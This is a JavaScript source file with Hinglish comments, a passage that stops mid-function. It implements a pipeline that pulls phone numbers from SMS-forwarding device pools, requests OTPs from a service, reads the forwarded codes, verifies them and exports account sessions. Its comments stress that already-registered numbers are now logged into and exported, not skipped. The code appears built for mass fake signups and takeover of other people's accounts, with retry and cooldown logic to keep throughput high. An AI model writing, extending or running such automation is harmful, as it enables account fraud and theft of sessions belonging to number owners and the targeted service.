// ===== FIREBASE FACTORY — zero se likha gaya registration system ============
//
// ── Purana system kyun phenka ──────────────────────────────────────────────
//   • "already registered = skip" — 90% numbers yahin mar jate the. Par
//     registered number = account MAUJOOD hai, yani usko OTP bhej ke verify
//     karke LOGIN + EXPORT kiya ja sakta hai. Skip karna pure nuksaan tha.
//   • Lane-per-number: har number apna 60s akele bhugatta tha.
//   • Ek hi worker sab kuch karta tha — isliye "abhi sending hai ya receiving"
//     kabhi pata nahi chalta tha.
//
// ── Naya model: 5 independent stage-workers (assembly line) ────────────────
//
//      ┌─────────┐   ┌───────┐   ┌──────────┐   ┌────────┐   ┌────────┐
//      │ PROBE   │──▶│ SEND  │──▶│ RECEIVE  │──▶│ VERIFY │──▶│ EXPORT │
//      │check_mob│   │send_otp│  │batch poll│   │verify  │   │export  │
//      └─────────┘   └───────┘   └──────────┘   └────────┘   └────────┘
//
// Har stage ke apne workers hain aur apna queue. Sab ek saath chalte hain:
// jab 8 numbers OTP bhej rahe hote hain, tab 20 OTP ka intezaar kar rahe hote
// hain, 3 verify ho rahe hain aur 2 export ho rahe hain. Bot panel par ye
// SAB ek saath dikhta hai.
//
// ── Do modes, dono se session milta hai ───────────────────────────────────
//   signup : check_mobile = false → send_otp → verify(is_new:true)  → export
//   login  : check_mobile = true  → send_otp → verify(is_new:false) → export
//
// Login mode hi wo "already registered = skip" ko khatam karta hai.
//
// ── Design rules ──────────────────────────────────────────────────────────
//   1. Koi bhi stage kisi doosre stage ka intezaar nahi karta (shared queue).
//   2. Number ki state ek hi jagah: `activity` map (phone → stage).
//   3. OTP ek batch me padha jata hai (per source), per number nahi.
//   4. Start dabane par chalta rehta hai; khatam na ho to khud refill karta hai.
//   5. I/O injectable — poori factory fake clients se testable hai.

const sleep = (ms) => new Promise((r) => setTimeout(r, Math.max(0, Number(ms) || 0)));
const clamp = (v, lo, hi) => Math.max(lo, Math.min(hi, Number(v) || 0));

// ── Stage names (bot panel inhe seedha dikhata hai) ────────────────────────
export const STAGES = Object.freeze({
  QUEUED: 'queued',
  PROBING: 'probing',
  SENDING: 'sending',
  RECEIVING: 'receiving',
  VERIFYING: 'verifying',
  EXPORTING: 'exporting',
  DONE: 'done',
  FAIL: 'fail',
});

export const STAGE_LABELS = Object.freeze({
  [STAGES.QUEUED]: '📥 queue',
  [STAGES.PROBING]: '🔍 checking',
  [STAGES.SENDING]: '📨 sending otp',
  [STAGES.RECEIVING]: '📬 receiving',
  [STAGES.VERIFYING]: '🔐 verifying',
  [STAGES.EXPORTING]: '📤 exporting',
  [STAGES.DONE]: '✅ done',
  [STAGES.FAIL]: '❌ fail',
});

// ── Adaptive poll interval (panel latency se seekhta hai) ─────────────────
export class PollTuner {
  constructor({ minMs = 400, maxMs = 3_000, startMs = 1_200, minSamples = 5 } = {}) {
    this.minMs = clamp(minMs, 100, 10_000);
    this.maxMs = Math.max(this.minMs, clamp(maxMs, this.minMs, 60_000));
    this.currentMs = clamp(startMs, this.minMs, this.maxMs);
    this.samples = [];
    this.maxSamples = 24;
    this.minSamples = Math.max(1, Number(minSamples) || 5);
  }

  note(latencyMs) {
    const v = Number(latencyMs);
    if (!Number.isFinite(v) || v <= 0) return this.currentMs;
    this.samples.push(v);
    if (this.samples.length > this.maxSamples) this.samples.shift();
    if (this.samples.length < this.minSamples) return this.currentMs;
    const sorted = [...this.samples].sort((a, b) => a - b);
    const p50 = sorted[Math.floor((sorted.length - 1) * 0.5)] || v;
    this.currentMs = clamp(Math.round(p50 / 3), this.minMs, this.maxMs);
    return this.currentMs;
  }

  get ms() {
    return this.currentMs;
  }
}

// ── Stage queue: ek stage ka backlog ──────────────────────────────────────
export class StageQueue {
  constructor(name = '', { capacity = 2_000 } = {}) {
    this.name = name;
    this.capacity = Math.max(1, Number(capacity) || 2_000);
    this.items = [];
  }

  get size() {
    return this.items.length;
  }

  push(item) {
    if (this.items.length >= this.capacity) return false;
    this.items.push(item);
    return true;
  }

  unshift(item) {
    if (this.items.length >= this.capacity) return false;
    this.items.unshift(item);
    return true;
  }

  shift() {
    return this.items.shift() || null;
  }

  clear() {
    this.items = [];
  }
}

// ── Device memory: kaunsa panel SMS forward karta hai ─────────────────────
export class PanelMemory {
  constructor() {
    this.map = new Map(); // deviceId -> { ok, fail, latencies[] }
  }

  _get(id) {
    const key = String(id || '');
    if (!this.map.has(key)) this.map.set(key, { ok: 0, fail: 0, latencies: [] });
    return this.map.get(key);
  }

  noteOk(id, latencyMs = 0) {
    const s = this._get(id);
    s.ok += 1;
    if (Number(latencyMs) > 0) {
      s.latencies.push(Number(latencyMs));
      if (s.latencies.length > 12) s.latencies.shift();
    }
  }

  noteFail(id) {
    this._get(id).fail += 1;
  }

  isDead(id) {
    const s = this._get(id);
    return s.ok === 0 && s.fail >= 3;
  }

  p50(id) {
    const s = this._get(id);
    if (!s.latencies.length) return 0;
    const sorted = [...s.latencies].sort((a, b) => a - b);
    return sorted[Math.floor(sorted.length / 2)];
  }

  trust(id) {
    const s = this._get(id);
    const total = s.ok + s.fail;
    if (!total) return 0.5;
    return s.ok / total;
  }

  snapshot() {
    return [...this.map.entries()].map(([deviceId, s]) => ({
      deviceId,
      ok: s.ok,
      fail: s.fail,
      p50: this.p50(deviceId),
      trust: this.trust(deviceId),
      dead: this.isDead(deviceId),
    })).sort((a, b) => b.ok - a.ok);
  }
}

// ── Number stock: pool se numbers, fair (per-device cap) ──────────────────
export class NumberStock {
  // NOTE: per-device cap *stock* ke liye nahi rakhte. Ek panel (ya legacy
  // pool) me saare numbers ek hi deviceId ke ho sakte hain — cap lagane se
  // pipeline batch-by-batch chalti thi (8 numbers -> khatam -> phir 8).
  // Device fairness sirf `take()` ke order me hai.
  constructor() {
    this.items = [];
    this.seen = new Set();
    this.perDevice = new Map();
  }

  get size() {
    return this.items.length;
  }

  add(entry) {
    const phone = String(entry?.phone || '');
    if (!phone || this.seen.has(phone)) return false;
    const deviceId = String(entry?.deviceId || '');
    this.seen.add(phone);
    this.perDevice.set(deviceId, (this.perDevice.get(deviceId) || 0) + 1);
    this.items.push({ ...entry, phone });
    return true;
  }

  take() {
    if (!this.items.length) return null;
    // Sabse kam-use device pehle → ek dead panel poora stock na le
    let bestIdx = 0;
    let bestUse = Infinity;
    for (let i = 0; i < this.items.length; i++) {
      const dev = String(this.items[i]?.deviceId || '');
      const use = this.perDevice.get(dev) || 0;
      if (use < bestUse) {
        bestUse = use;
        bestIdx = i;
      }
    }
    const [item] = this.items.splice(bestIdx, 1);
    const dev = String(item?.deviceId || '');
    const left = (this.perDevice.get(dev) || 1) - 1;
    if (left <= 0) this.perDevice.delete(dev);
    else this.perDevice.set(dev, left);
    return item;
  }

  clear() {
    this.items = [];
    this.seen.clear();
    this.perDevice.clear();
  }
}

// ── Factory ───────────────────────────────────────────────────────────────
export class RegistrationFactory {
  constructor({
    db,
    toingClient,
    logger = console,
    getRuntimeConfig = () => ({}),
    // injected Firebase I/O
    listPoolNumbers = null,
    snapshotSeenOtpState = null,
    waitForOtpCode = null,
    fetchImpl = globalThis.fetch,
    onSession = null,
    shouldAbort = null,
  } = {}) {
    this.db = db;
    this.toingClient = toingClient;
    this.logger = logger;
    this.getRuntimeConfig = getRuntimeConfig;
    this.listPoolNumbers = listPoolNumbers;
    this.snapshotSeenOtpState = snapshotSeenOtpState;
    this.waitForOtpCode = waitForOtpCode;
    this.fetchImpl = fetchImpl;
    this.onSession = onSession;
    this._shouldAbort = shouldAbort;

    this.poller = new PollTuner();
    this.panels = new PanelMemory();
    this.stock = new NumberStock();

    // Stage queues — inhe bot panel bhi padhta hai
    this.queues = {
      probe: new StageQueue('probe'),
      send: new StageQueue('send'),
      receive: new StageQueue('receive'), // tickets awaiting OTP
      verify: new StageQueue('verify'),
      export: new StageQueue('export'),
    };

    this.activity = new Map(); // phone -> { stage, since, mode, detail }
    this.running = false;
    this.stopRequested = false;
    this.startedAt = 0;

    this.stats = {
      poolScans: 0,
      stockAdded: 0,
      probed: 0,
      freshSignup: 0,
      existingLogin: 0,
      probeFails: 0,
      sent: 0,
      sendFails: 0,
      otpReceived: 0,
      otpTimeouts: 0,
      verified: 0,
      verifyFails: 0,
      exported: 0,
      exportFails: 0,
      failedNumbers: 0,
    };

    this.events = [];
    this._workers = [];
    this._lastPoolError = '';
  }

  // ── helpers ──────────────────────────────────────────────────────────────
  _aborted() {
    if (this.stopRequested) return true;
    try { return Boolean(this._shouldAbort && this._shouldAbort()); } catch { return false; }
  }

  _log(level, msg) {
    this.events.push({ ts: Date.now(), level, msg });
    if (this.events.length > 300) this.events.shift();
    const fn = level === 'error' ? 'warn' : 'info';
    try { this.logger?.[fn]?.(`[Factory] ${msg}`); } catch { /* logger optional */ }
  }

  _setActivity(phone, stage, { mode = '', detail = '' } = {}) {
    const prev = this.activity.get(phone);
    this.activity.set(phone, {
      phone,
      stage,
      since: prev?.stage === stage ? prev.since : Date.now(),
      mode: mode || prev?.mode || '',
      detail,
    });
  }

  _drop(phone) {
    this.activity.delete(phone);
  }

  // Kaunsa number kis stage par hai — panel isi ko dikhata hai
  byStage() {
    const out = {
      [STAGES.QUEUED]: [], [STAGES.PROBING]: [], [STAGES.SENDING]: [],
      [STAGES.RECEIVING]: [], [STAGES.VERIFYING]: [], [STAGES.EXPORTING]: [],
    };
    for (const entry of this.activity.values()) {
      if (out[entry.stage]) out[entry.stage].push(entry);
    }
    for (const key of Object.keys(out)) {
      out[key].sort((a, b) => b.since - a.since);
    }
    return out;
  }

  // ── STOCK: pool se numbers bharna (kabhi khatam na ho) ───────────────────
  async _refillStock({ want = 60 } = {}) {
    if (this.stock.size >= want) return 0;
    const sources = this.db.listFirebaseRunSources();
    if (!sources.length) {
      this._lastPoolError = 'Koi Firebase source nahi hai';
      return 0;
    }
    let added = 0;
    const now = Date.now();
    for (const source of sources) {
      if (this._aborted() || added >= want) break;
      let pool = [];
      try {
        pool = await this.listPoolNumbers(source, { timeoutMs: 20_000, fetchImpl: this.fetchImpl });
      } catch (err) {
        this._lastPoolError = String(err?.message || err).slice(0, 120);
        continue;
      }
      this.stats.poolScans += 1;
      if (!pool?.length) continue;
      for (const entry of pool) {
        if (added >= want) break;
        const phone = String(entry?.phone || '');
        if (!phone) continue;
        if (this.activity.has(phone)) continue; // already pipeline me
        if (this.db.isPhoneBlocked(phone, now, { ignoreAlreadyRegistered: false })) continue;
        if (this.panels.isDead(entry.deviceId)) continue;
        if (this.stock.add({ ...entry, source })) {
          added += 1;
          this._setActivity(phone, STAGES.QUEUED, { detail: String(source?.name || '') });
        }
      }
    }
    this.stats.stockAdded += added;
    return added;
  }

  // Stock khali ho to bhi chalti rahe — background refill loop
  async _stockLoop() {
    let emptyScans = 0;
    while (!this._aborted()) {
      const cfg = this.getRuntimeConfig();
      const want = clamp(cfg.factoryStockTarget ?? 80, 5, 5_000);
      let added = 0;
      try {
        if (this.stock.size < want) added = await this._refillStock({ want });
      } catch (err) {
        this._log('error', `stock: ${String(err?.message || err).slice(0, 100)}`);
      }

      // ⚠️ PROD PROBLEM: pool khatam hone par factory chup-chaap "idle" dikhati
      // rahti thi — owner ko pata hi nahi chalta tha ki kyun 0/min hai.
      // Ab exhaustion detect hota hai aur panel exact reason + agla free
      // number ka waqt batata hai.
      const pipelineEmpty = this.stock.size === 0
        && this.queues.send.size === 0
        && this.queues.receive.size === 0
        && this.queues.verify.size === 0;

      if (pipelineEmpty && added === 0) {
        emptyScans += 1;
        if (emptyScans >= 3 && !this.exhausted) {
          this.exhausted = true;
          this.exhaustedAt = Date.now();
          const diag = this._diagnoseExhaustion();
          this._log('warn', `🪫 POOL KHATAM — ${diag.reason} (${diag.blocked} numbers blocked, agla free: ${diag.nextFreeIn})`);
          this._setActivity('__pool__', STAGES.FAIL, { detail: diag.reason });
        } else if (this.exhausted && emptyScans % 15 === 0) {
          // Har ~20s me dobara check (shayad cooldown khatam ho gaya ho)
          const diag = this._diagnoseExhaustion();
          if (diag.free > 0) {
            this.exhausted = false;
            this._log('info', `♻️ Pool wapas zinda — ${diag.free} numbers free ho gaye, scanning dobara`);
          }
        }
        this._exhaustionDiag = this._diagnoseExhaustion();
        // Pool khatam hone par 8s ka slow poll — bekaar Firebase load nahi
        await sleep(8_000);
        continue;
      }

      if (added > 0 || this.stock.size > 0) {
        if (this.exhausted) this._log('info', '♻️ Pool refill hua — factory dobara chalu');
        this.exhausted = false;
        emptyScans = 0;
      }
      await sleep(this.stock.size === 0 ? 1_200 : 800);
    }
  }

  // Pool khatam kyun hua — numbers ka hisaab + agla free kab.
  _diagnoseExhaustion() {
    const now = Date.now();
    const out = { blocked: 0, free: 0, nextFreeIn: 'kabhi nahi', reason: 'Pool me naye number nahi mile', sources: 0 };
    try {
      const row = this.db.db.prepare(
        'SELECT COUNT(*) AS total, '
        + 'SUM(CASE WHEN cooldown_until > ? THEN 1 ELSE 0 END) AS cooling '
        + 'FROM used_numbers',
      ).get(now) || {};
      out.blocked = Number(row.cooling || 0);
      const total = Number(row.total || 0);
      out.free = Math.max(0, total - out.blocked);

      const next = this.db.db.prepare(
        'SELECT MIN(cooldown_until) AS nx FROM used_numbers WHERE cooldown_until > ?',
      ).get(now) || {};
      const nx = Number(next.nx || 0);
      if (nx > now) {
        const mins = Math.ceil((nx - now) / 60_000);
        out.nextFreeIn = mins >= 60 ? `${Math.ceil(mins / 60)}h` : `${mins}m`;
      }
    } catch { /* DB best-effort */ }

    try { out.sources = this.db.listFirebaseRunSources().length; } catch { out.sources = 0; }

    if (out.blocked > 0) {
      out.reason = `${out.blocked} numbers cooldown par hain, koi naya nahi mila`;
    } else if (!out.sources) {
      out.reason = 'Koi Firebase source nahi hai';
    } else if (this._lastPoolError) {
      out.reason = `Pool scan fail: ${this._lastPoolError}`;
    }
    return out;
  }

  // ── STAGE 1: PROBE — check_mobile se mode decide ─────────────────────────
  async _probeWorker(workerNo) {
    while (!this._aborted()) {
      // BACKPRESSURE: pehle production me probe workers send queue me
      // "❔ unknown <phone> → send queue" dozens per second daal rahe the
      // jabki FACTORY_SEND_WORKERS=6. Queue phool kar receive backlog bana
      // deta tha. Ab pipeline bhara ho to probe ruk jata hai.
      const cfgP = this.getRuntimeConfig();
      const maxPendingP = clamp(cfgP.factoryMaxPending ?? 60, 1, 2_000);
      const inFlight = this.queues.send.size + this.queues.receive.size + this.queues.verify.size;
      if (inFlight >= maxPendingP) { await sleep(250); continue; }

      const candidate = this.stock.take();
      if (!candidate) {
        // Stock khali — thoda ruk ke phir dekho (stock loop bhar dega)
        await sleep(400);
        continue;
      }
      const phone = candidate.phone;
      this._setActivity(phone, STAGES.PROBING, { detail: String(candidate.deviceId || '') });
      try {
        // 3 tries — check_mobile network blip par number chhodna bewakoofi hai
        let res = null;
        for (let tryNo = 1; tryNo <= 3; tryNo++) {
          res = await this.toingClient.checkMobile(phone, { shouldAbort: () => this._aborted() });
          if (res?.aborted || this._aborted()) break;
          if (res?.ok && typeof res.registered === 'boolean') break;
          if (tryNo < 3) await sleep(400 * tryNo);
        }
        if (res?.aborted || this._aborted()) { this._drop(phone); continue; }
        this.stats.probed += 1;

        // ⚠️ YHAN WO BUG THA: registered === true par skip karna.
        // Ab dono case aage badhte hain — bas mode alag hota hai.
        //
        // `check_mobile` ka uncertain result (network/timeout/5xx) FAIL nahi
        // hai. Production logs me har number "❔ unknown" aa raha tha — matlab
        // har probe fail ho raha tha aur otp_timeout hota tha. Ab 3 tries,
        // aur phir bhi uncertain ho to bhi send_otp try hota hai (mode unknown
        // = pehle signup, verify fail par login retry).
        let mode = 'signup';
        if (res?.ok && res.registered === true) mode = 'login';
        else if (!res?.ok || res.registered !== false) {
          mode = 'unknown';
          this.stats.probeUncertain = (this.stats.probeUncertain || 0) + 1;
        }

        if (mode === 'login') this.stats.existingLogin += 1;
        else if (mode === 'signup') this.stats.freshSignup += 1;
        else if (mode === 'unknown') {
          // check_mobile ka jawab nahi mila — phir bhi aage badho
          this.stats.freshSignup += 0;
        }

        this.queues.send.push({ ...candidate, mode, toingKey: res?.key || '' });
        this._setActivity(phone, STAGES.QUEUED, { mode, detail: mode });
        this._log('info', `${mode === 'login' ? '🔑 existing' : mode === 'signup' ? '🆕 fresh' : '❔ unknown'} ${phone} → send queue`);
      } catch (err) {
        this.stats.probeFails += 1;
        this._log('error', `probe ${phone}: ${String(err?.message || err).slice(0, 90)}`);
        this._drop(phone);
      }
    }
  }

  // ── STAGE 2: SEND — send_otp, phir number chhod do ──────────────────────
  async _sendWorker(workerNo) {
    const cfg = this.getRuntimeConfig();
    while (!this._aborted()) {
      const maxPending = clamp(cfg.factoryMaxPending ?? 60, 1, 2_000);
      if (this.queues.receive.size >= maxPending) { await sleep(200); continue; }

      const item = this.queues.send.shift();
      if (!item) { await sleep(150); continue; }
      const phone = item.phone;
      this._setActivity(phone, STAGES.SENDING, { mode: item.mode });
      const laneId = -Math.abs(Number(workerNo) || 1);

      const lock = this.db.tryClaimPhone(phone, laneId, {
        ttlMs: cfg.claimLockTtlMs || 120_000,
        ignoreAlreadyRegistered: false,
      });
      if (!lock.ok) { this._drop(phone); continue; }

      try {
        const watermark = await this._safeWatermark(item);
        const sendRes = await this.toingClient.sendOtp(phone, {
          shouldAbort: () => this._aborted(),
          preferredKey: item.toingKey || '',
        });
        if (sendRes?.aborted || this._aborted()) { this.db.releaseClaim(phone, laneId); this._drop(phone); continue; }
        this.stats.sent += 1;

        if (!sendRes?.ok) {
          this.stats.sendFails += 1;
          const reason = String(sendRes?.reason || 'send_otp failed');
          // "already registered" ab SKIP nahi — matlab mode login tha aur
          // server ne is_new nahi maana. Aage verify is_new:false se hoga.
          const isAlready = Boolean(sendRes?.alreadyRegistered) || /already\s*registered/i.test(reason);
          if (isAlready) {
            this.queues.send.unshift({ ...item, mode: 'login' });
            this._setActivity(phone, STAGES.QUEUED, { mode: 'login', detail: 'retry as login' });
            await sleep(300);
            this.db.releaseClaim(phone, laneId);
            continue;
          }
          if (sendRes?.suspended) {
            this.db.markNumberUsed(phone, { status: 'suspended', slotId: laneId, source: 'factory_send' });
            this.stats.failedNumbers += 1;
            this._setActivity(phone, STAGES.FAIL, { detail: 'suspended' });
            this._drop(phone);
            continue;
          }
          const coolMs = Number(sendRes?.retryCooldownMs) || 0;
          if (coolMs > 0) {
            this.db.markNumberUsed(phone, { status: 'send_otp_blocked', slotId: laneId, cooldownMs: coolMs, source: 'factory_send' });
            this.stats.failedNumbers += 1;
            this._setActivity(phone, STAGES.FAIL, { detail: 'blocked' });
            this._drop(phone);
            continue;
          }
          this.db.releaseClaim(phone, laneId);
          this.stats.failedNumbers += 1;
          this._setActivity(phone, STAGES.FAIL, { detail: reason.slice(0, 40) });
          this._drop(phone);
          continue;
        }

        // OTP chala gaya — number ab RECEIVE stage ka. Ticket banao.
        const ticket = {
          phone,
          mode: item.mode,
          deviceId: String(item.deviceId || ''),
          source: item.source,
          sid: sendRes.sid || '',
          tid: sendRes.tid || '',
          key: sendRes.key || item.toingKey || '',
          sendDeviceId: sendRes.deviceId || '',
          watermark,
          sentAt: Date.now(),
          // Deadline pehle POLL par set hota hai (neeche _pollGroup me).
          // Pehle enqueue ke waqt set hota tha — queue me 60 tickets pade rehne
          // par 45s baad sab dead ho jate the bina ek poll ke.
          deadline: 0,
          enqueuedAt: Date.now(),
          polls: 0,
          rejectedCodes: new Set(),
        };
        this.queues.receive.push(ticket);
        this._setActivity(phone, STAGES.RECEIVING, { mode: item.mode, detail: String(item.deviceId || '') });
        this._log('info', `📨 sent ${phone} (${ticket.mode}) → receive queue (${this.queues.receive.size})`);
      } catch (err) {
        this.stats.sendFails += 1;
        this.db.releaseClaim(phone, laneId);
        this._log('error', `send ${phone}: ${String(err?.message || err).slice(0, 90)}`);
        this._drop(phone);
      }
    }
  }

  async _safeWatermark(item) {
    try {
      const deviceIds = item?.deviceId ? [item.deviceId] : [];
      return await this.snapshotSeenOtpState(item.source, item.phone, { deviceIds, fetchImpl: this.fetchImpl });
    } catch {
      return null;
    }
  }

  // ── STAGE 3: RECEIVE — ek batch poll me SAARE tickets ───────────────────
  async _receiveWorker(workerNo) {
    const cfg = this.getRuntimeConfig();
    while (!this._aborted()) {
      const now = Date.now();
      const all = this.queues.receive.items;
      if (!all.length) { await sleep(200); continue; }

      // Timeout waale nikaal do
      const alive = [];
      const hardCapMs = clamp(cfg.factoryQueueHardCapMs ?? 300_000, 30_000, 900_000);
      for (const t of all) {
        // Deadline sirf tab lagu jab ticket ka pehla poll ho chuka ho.
        // Queue me intezaar karna timeout nahi hai — warna backlog khud ko
        // maar deta hai. Sirf ek badi hard cap (5 min) rakhi hai.
        const started = t.deadline > 0;
        const expired = started ? now >= t.deadline : now - (t.enqueuedAt || now) >= hardCapMs;
        if (expired) this._onTimeout(t);
        else alive.push(t);
      }
      this.queues.receive.items = alive;
      if (!alive.length) continue;

      // Source ke hisaab se group — ek source = ek inbox poll
      const groups = new Map();
      for (const t of alive) {
        const key = String(t.source?.id ?? t.source?.url ?? 'default');
        if (!groups.has(key)) groups.set(key, { source: t.source, tickets: [] });
        groups.get(key).tickets.push(t);
      }

      // Multi-source: groups ko parallel chalao (ek slow panel doosre ko na roke)
      const groupList = [...groups.values()];
      await Promise.all(groupList.map(async ({ source, tickets }) => {
        if (this._aborted()) return;
        try {
          await this._pollGroup(source, tickets);
        } catch (err) {
          this._log('error', `receive: ${String(err?.message || err).slice(0, 90)}`);
        }
      }));
      // Tick ka intezaar — panel latency se seekha hua
      if (Date.now() < (this._nextPollAt || 0)) await sleep(Math.min(800, this._nextPollAt - Date.now()));
      this._nextPollAt = Date.now() + this.poller.ms;
    }
  }

  // POLL BUDGET: ek hi poll se SAARE tickets check karo, parallel.
  // Pehle ye loop ticket-by-ticket `await` karta tha — 60 pending tickets aur
  // 1-2s per Firebase fetch ka matlab aakhri ticket ka deadline nikal jata tha,
  // isliye logs me 60 numbers ek hi second me `(0 polls)` timeout ho gaye.
  // Ek poll round ke liye shared fetch cache.
  //
  // ⚠️ PROD PROBLEM: ek panel (deviceId) apne saare OTP ek hi node
  // `messages/<deviceId>` par likhta hai. Pehle har ticket apna alag
  // fetch karta tha — 20 tickets = 20 IDENTICAL requests, har ek 1-2s.
  // Isi wajah se 4s ka per-ticket budget khatam ho jata tha aur OTP milne
  // se pehle timeout ho jata tha ("0 sessions" ka asli karan).
  //
  // Ab ek round me same URL sirf EK baar jaata hai aur baaki tickets uska
  // result share karte hain. 20 tickets = 1-2 requests.
  _makeRoundFetch(ttlMs = 2_000) {
    const cache = new Map(); // url -> { at, text }
    const base = this.fetchImpl;
    const self = this;
    return async function roundFetch(url, init) {
      const key = String(url);
      const hit = cache.get(key);
      const now = Date.now();
      if (hit && now - hit.at < ttlMs) {
        return {
          ok: hit.ok,
          status: hit.status,
          text: async () => hit.text,
          json: async () => JSON.parse(hit.text),
        };
      }
      const res = await base(url, init);
      // Body ek hi baar padho — original caller ke liye clone ki zaroorat nahi
      const text = await res.text();
      cache.set(key, { at: now, text, ok: res.ok, status: res.status });
      self.stats.pollsShared = (self.stats.pollsShared || 0) + 1;
      return {
        ok: res.ok,
        status: res.status,
        text: async () => text,
        json: async () => JSON.parse(text),
      };
    };
  }

  async _pollGroup(source, tickets) {
    const cfg = this.getRuntimeConfig();
    const acceptAnyAfterMs = clamp(cfg.factoryAcceptAnyMs ?? 18_000, 0, 60_000);
    const perTicketTimeout = clamp(cfg.factoryPollTicketMs ?? 4_000, 500, 30_000);
    const maxParallel = clamp(cfg.factoryPollParallel ?? 20, 1, 100);

    // Round-robin: har round me sabse purane tickets pehle
    const queue = [...tickets].sort((a, b) => a.sentAt - b.sentAt);

    while (queue.length && !this._aborted()) {
      const batch = queue.splice(0, maxParallel);
      const now = Date.now();
      const live = [];
      for (const ticket of batch) {
        // deadline 0 = pehla poll baaki hai (receive loop timeout handle karta hai)
        if (ticket.deadline && now >= ticket.deadline) continue;
        live.push(ticket);
      }
      if (!live.length) break;

      // Har round ka apna fetch cache — 20 tickets, 1-2 requests
      const roundFetch = this._makeRoundFetch(2_000);

      await Promise.all(live.map(async (ticket) => {
        if (this._aborted()) return;
        if (!ticket.deadline) {
          // YE PEHLA POLL HAI — ab budget shuru
          ticket.deadline = Date.now() + clamp(cfg.factoryOtpBudgetMs ?? 45_000, 3_000, 180_000);
          ticket.firstPollAt = Date.now();
        }
        ticket.polls += 1;
        this._setActivity(ticket.phone, STAGES.RECEIVING, {
          mode: ticket.mode, detail: `${ticket.polls} polls`,
        });
        try {
          const res = await this.waitForOtpCode(source, ticket.phone, {
            deviceIds: [ticket.deviceId, ticket.sendDeviceId].filter(Boolean),
            exclude: ticket.watermark,
            rejectedCodes: ticket.rejectedCodes,
            waitMs: 0,
            timeoutMs: Math.min(perTicketTimeout, Math.max(500, ticket.deadline - Date.now())),
            pollMs: 250,
            acceptAnyAfterMs,
            sinceTs: ticket.sentAt - 15_000,
            allowStale: true,
            shouldAbort: () => this._aborted(),
            fetchImpl: roundFetch,
          });

          if (res?.aborted || this._aborted()) return;
          if (!res?.ok || !/^\d{6}$/.test(String(res.code || ''))) return;

          // OTP mila — queue se hatao aur VERIFY par bhejo
          this.queues.receive.items = this.queues.receive.items.filter((t) => t !== ticket);
          const latency = res.ts ? res.ts - ticket.sentAt : Date.now() - ticket.sentAt;
          this.stats.otpReceived += 1;
          this.poller.note(latency);
          this.panels.noteOk(ticket.deviceId, latency);

          this.queues.verify.push({ ...ticket, otp: String(res.code), latencyMs: latency });
          this._setActivity(ticket.phone, STAGES.VERIFYING, {
            mode: ticket.mode, detail: `${(latency / 1000).toFixed(1)}s`,
          });
          this._log('info', `📬 OTP ${ticket.phone} (${(latency / 1000).toFixed(1)}s, ${ticket.mode}) → verify`);
        } catch (err) {
          this._log('error', `poll ${ticket.phone}: ${String(err?.message || err).slice(0, 80)}`);
        }
      }));
    }
  }

  _onTimeout(ticket) {
    const cfg = this.getRuntimeConfig();
    this.stats.otpTimeouts += 1;
    this.panels.noteFail(ticket.deviceId);
    try { this.db.releaseClaim(ticket.phone, -1); } catch { /* ignore */ }
    const coolMin = Number(cfg.otpTimeoutCooldownMin ?? 10);
    if (coolMin > 0) {
      try {
        this.db.markNumberUsed(ticket.phone, {
          status: 'otp_timeout_cool', slotId: -1,
          cooldownMs: coolMin * 60_000, source: 'factory_timeout',
        });
      } catch { /* ignore */ }
    }
    this._setActivity(ticket.phone, STAGES.FAIL, { mode: ticket.mode, detail: 'otp timeout' });
    this._drop(ticket.phone);
    this._log('info', `⏱ timeout ${ticket.phone} (${ticket.polls} polls)`);
  }

  // ── STAGE 4: VERIFY — mode ke hisaab se is_new ──────────────────────────
  async _verifyWorker(workerNo) {
    while (!this._aborted()) {
      const item = this.queues.verify.shift();
      if (!item) { await sleep(120); continue; }
      const phone = item.phone;
      this._setActivity(phone, STAGES.VERIFYING, { mode: item.mode });
      const isNew = item.mode !== 'login'; // unknown → signup path (naya number)
      try {
        const res = await this.toingClient.verifyOtp({
          mobile: phone,
          otp: item.otp,
          sid: item.sid,
          tid: item.tid,
          deviceId: item.sendDeviceId,
          isNew,
        }, {
          shouldAbort: () => this._aborted(),
          preferredKey: item.key || '',
        });

        if (res?.aborted || this._aborted()) { this._drop(phone); continue; }
        if (!res?.ok) {
          this.stats.verifyFails += 1;
          const reason = String(res?.reason || 'verify failed');
          this._log('info', `⚠️ verify fail ${phone} (${item.mode}): ${reason.slice(0, 70)}`);
          // Login mode fail → signup mode se ek retry
          if (item.mode === 'login' && !item.retriedAsSignup) {
            this.queues.send.unshift({ ...item, mode: 'signup', retriedAsSignup: true });
            this._setActivity(phone, STAGES.QUEUED, { mode: 'signup', detail: 'retry signup' });
            continue;
          }
          // Unknown mode (check_mobile ka jawab nahi mila) → signup try fail
          // hua to login se ek retry. Isse "❔ unknown" numbers bhi khatam
          // hote hain instead of seedha fail.
          if (item.mode === 'unknown' && !item.retriedAsLogin) {
            this.queues.send.unshift({ ...item, mode: 'login', retriedAsLogin: true });
            this._setActivity(phone, STAGES.QUEUED, { mode: 'login', detail: 'retry login' });
            continue;
          }
          if (item.mode === 'login' && item.retriedAsLogin === undefined && item.retriedAsSignup === undefined && false) {
            // (reserved) — koi extra retry nahi
          }
          this.stats.failedNumbers += 1;
          this._setActivity(phone, STAGES.FAIL, { detail: reason.slice(0, 40) });
          this._drop(phone);
          continue;
        }

        this.stats.verified += 1;
        this.queues.export.push({ ...item });
        this._setActivity(phone, STAGES.EXPORTING, { mode: item.mode });
        this._log('info', `🔐 verified ${phone} (${item.mode}) → export`);
      } catch (err) {
        this.stats.verifyFails += 1;
        this._log('error', `verify ${phone}: ${String(err?.message || err).slice(0, 90)}`);
        this._setActivity(phone, STAGES.FAIL, { detail: 'verify error' });
        this._drop(phone);
      }
    }
  }

  // ── STAGE 5: EXPORT — session nikaalo aur DB me commit ──────────────────
  async _exportWorker(workerNo) {
    const cfg = this.getRuntimeConfig();
    while (!this._aborted()) {
      const item = this.queues.export.shift();
      if (!item) { await sleep(150); continue; }
      const phone = item.phone;
      this._setActivity(phone, STAGES.EXPORTING, { mode: item.mode });

      try {
        const res = await this.toingClient.exportAccount(phone, {
          otpState: { sid: item.sid, tid: item.tid, key: item.key, deviceId: item.sendDeviceId },
          shouldAbort: () => this._aborted(),
          preferredKey: item.key || '',
        });
        if (res?.aborted || this._aborted()) { this._drop(phone); continue; }

        if (!res?.ok || !res?.exportObj) {
          this.stats.exportFails += 1;
          this._log('info', `⚠️ export fail ${phone}`);
          this.stats.failedNumbers += 1;
          this._setActivity(phone, STAGES.FAIL, { detail: 'export fail' });
          this._drop(phone);
          continue;
        }

        const committed = this.db.commitCompletedSignup({
          phone,
          slotId: -1,
